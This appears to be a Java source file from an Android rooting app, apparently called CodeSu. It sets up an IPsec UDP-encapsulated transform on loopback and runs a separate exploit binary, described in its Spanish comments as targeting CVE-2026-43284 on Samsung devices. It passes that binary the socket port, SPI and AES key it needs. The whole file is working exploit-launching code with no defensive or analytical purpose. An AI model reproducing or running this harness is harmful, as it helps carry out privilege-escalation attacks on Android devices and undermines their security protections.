package com.codehub.app.codesu.util;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;

import java.io.BufferedReader;
import java.io.File;
import java.io.IOException;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.security.SecureRandom;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.TimeUnit;

/**
 * Puente IPsec que usa el exploit CVE-2026-43284.
 *
 * <p>Clase separada a proposito: {@link android.net.IpSecManager} solo existe
 * desde API 28 y el motor se carga en toda la app. Aislando las llamadas aqui,
 * los dispositivos Android 7 no cargan nunca estas referencias.
 */
final class CodeSuSamsungIpsec {

    private CodeSuSamsungIpsec() {
    }

    /**
     * Ejecuta el binario del exploit con un socket UDP encapsulado y devuelve
     * su codigo de salida.
     */
    static int run(Context context, File exploit, CodeSuSamsungRoot.LineLogger logger,
                   long timeoutSeconds) throws Exception {
        Context app = context.getApplicationContext();
        IpSecManager ipsec = (IpSecManager) app.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) throw new IllegalStateException("IpSecManager no disponible");

        IpSecManager.UdpEncapsulationSocket encapSock = ipsec.openUdpEncapsulationSocket();
        try {
            InetAddress loopback = InetAddress.getByName("127.0.0.1");
            IpSecManager.SecurityParameterIndex spiObj = ipsec.allocateSecurityParameterIndex(loopback);
            try {
                byte[] aesKey = new byte[32];
                new SecureRandom().nextBytes(aesKey);

                DatagramSocket senderSock = new DatagramSocket();
                int senderPort = senderSock.getLocalPort();
                senderSock.close();

                IpSecTransform transform = new IpSecTransform.Builder(app)
                        .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, aesKey))
                        .setIpv4Encapsulation(encapSock, senderPort)
                        .buildTransportModeTransform(loopback, spiObj);
                try {
                    return runBinary(exploit, logger, encapSock.getPort(), spiObj.getSpi(),
                            aesKey, senderPort, timeoutSeconds);
                } finally {
                    transform.close();
                }
            } finally {
                spiObj.close();
            }
        } finally {
            encapSock.close();
        }
    }

    private static int runBinary(File bin, CodeSuSamsungRoot.LineLogger logger, int encapPort,
                                 int spi, byte[] aesKey, int senderPort, long timeoutSeconds)
            throws Exception {
        List<String> cmd = new ArrayList<>();
        cmd.add(bin.getAbsolutePath());
        cmd.add("--encap-port");
        cmd.add(String.valueOf(encapPort));
        cmd.add("--sender-port");
        cmd.add(String.valueOf(senderPort));
        cmd.add("--spi");
        cmd.add(Integer.toUnsignedString(spi));
        cmd.add("--aes-key");
        cmd.add(hex(aesKey));

        ProcessBuilder pb = new ProcessBuilder(cmd);
        pb.redirectErrorStream(true);
        Process process = pb.start();
        Thread outputReader = new Thread(() -> {
            try (BufferedReader reader = new BufferedReader(
                    new InputStreamReader(process.getInputStream()))) {
                String line;
                while ((line = reader.readLine()) != null) {
                    if (logger != null) logger.log(line);
                }
            } catch (IOException ignored) {
            }
        }, "codesu-exploit-output");
        outputReader.setDaemon(true);
        outputReader.start();

        if (!process.waitFor(timeoutSeconds, TimeUnit.SECONDS)) {
            process.destroyForcibly();
            throw new IOException("El exploit no termino en " + timeoutSeconds + " segundos");
        }
        outputReader.join(2_000L);
        return process.exitValue();
    }

    private static String hex(byte[] bytes) {
        StringBuilder builder = new StringBuilder(bytes.length * 2);
        for (byte value : bytes) {
            builder.append(String.format("%02x", value));
        }
        return builder.toString();
    }
}
